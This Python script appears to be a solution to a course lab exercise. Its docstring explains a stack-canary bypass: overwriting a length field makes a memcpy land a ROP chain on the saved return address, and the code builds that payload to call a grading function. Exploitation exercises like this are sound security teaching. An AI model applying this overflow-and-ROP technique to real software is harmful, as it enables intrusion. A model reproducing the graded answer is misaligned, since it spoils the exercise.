#!/usr/bin/env python3
"""Task 4: build the payload for attack/dark-log (bypassing the stack canary).

input() lays out one struct on the stack:

    offset   0 .. 127   expression[128]   (gets writes here, no bound)
    offset 128 .. 255   logMsg[128]
    offset 256 .. 259   len               (int, set to 0 before gets)
    offset 260 .. 267   pad[8]
    offset 280 .. 287   canary            (read from %fs:0x28)
    offset 288          saved rbp
    offset 296          saved return address

and afterwards does

    memcpy(f.logMsg + f.len, f.expression, sizeof(f.expression));   // 128 bytes

The canary sits *after* len, so a 260-byte input overwrites len without ever
touching the canary: gets() stops at offset 260 (its NUL terminator lands at
260, still inside the frame) and the canary check at the end of input() passes.

The overwritten len turns the memcpy into an arbitrary write: with
len = 168 the destination is

    logMsg + 168 = (rbp - 0xa0) + 168 = rbp + 8

which is exactly the saved return address -- one slot *above* the canary, so
the chain is written past the protection instead of through it.

Chain (the first 128 bytes of expression become the new stack):
    offset 0   0x00000000004018a3   pop rdi; ret  (__libc_csu_init+99)
    offset 8   0x0000000000000004   -> rdi, the grade argument
    offset 16  0x0000000000401677   grade_eval
"""
import struct
import sys

EXPR_LEN = 128           # sizeof(f.expression); also the memcpy size
LOGMSG_OFF = 0x80         # logMsg starts 128 bytes after expression
RET_SLOT = 296            # saved return address, offset from expression

POP_RDI_RET = 0x4018A3
GRADE_EVAL = 0x401677

# len such that logMsg + len == the saved return address slot
LEN = RET_SLOT - LOGMSG_OFF


def qword(value):
    return struct.pack("<Q", value)


chain = (
    qword(POP_RDI_RET)
    + qword(4)
    + qword(GRADE_EVAL)
    + b"A" * (EXPR_LEN - 24)      # rest of expression, copied above the canary
)

payload = (
    chain                          # offsets   0 .. 127  -> written to rbp+8..
    + b"B" * EXPR_LEN              # offsets 128 .. 255  (logMsg, irrelevant)
    + struct.pack("<I", LEN)       # offsets 256 .. 259  (len)
    + b"\n"
)

sys.stdout.buffer.write(payload)
